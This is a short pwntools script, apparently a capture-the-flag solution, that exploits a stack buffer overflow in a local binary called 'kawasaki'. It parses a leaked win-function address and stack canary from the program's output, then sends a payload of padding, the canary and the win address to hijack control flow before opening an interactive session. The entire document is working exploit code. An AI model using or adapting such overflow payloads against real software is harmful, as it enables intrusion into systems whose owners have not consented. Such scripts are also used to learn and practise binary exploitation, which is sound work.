from pwn import *

p = process("./binaries/kawasaki")

p.recvuntil(b'@')
win = int(p.recvuntil(b'\n', drop=True), 16)
p.recvuntil(b'[')
canary = int(p.recvuntil(b']', drop=True), 16)

payload = b'A' * (0x40 - 0x11) + p64(canary) + b'a' * 17 + p64(win)
p.sendline(payload);
p.interactive()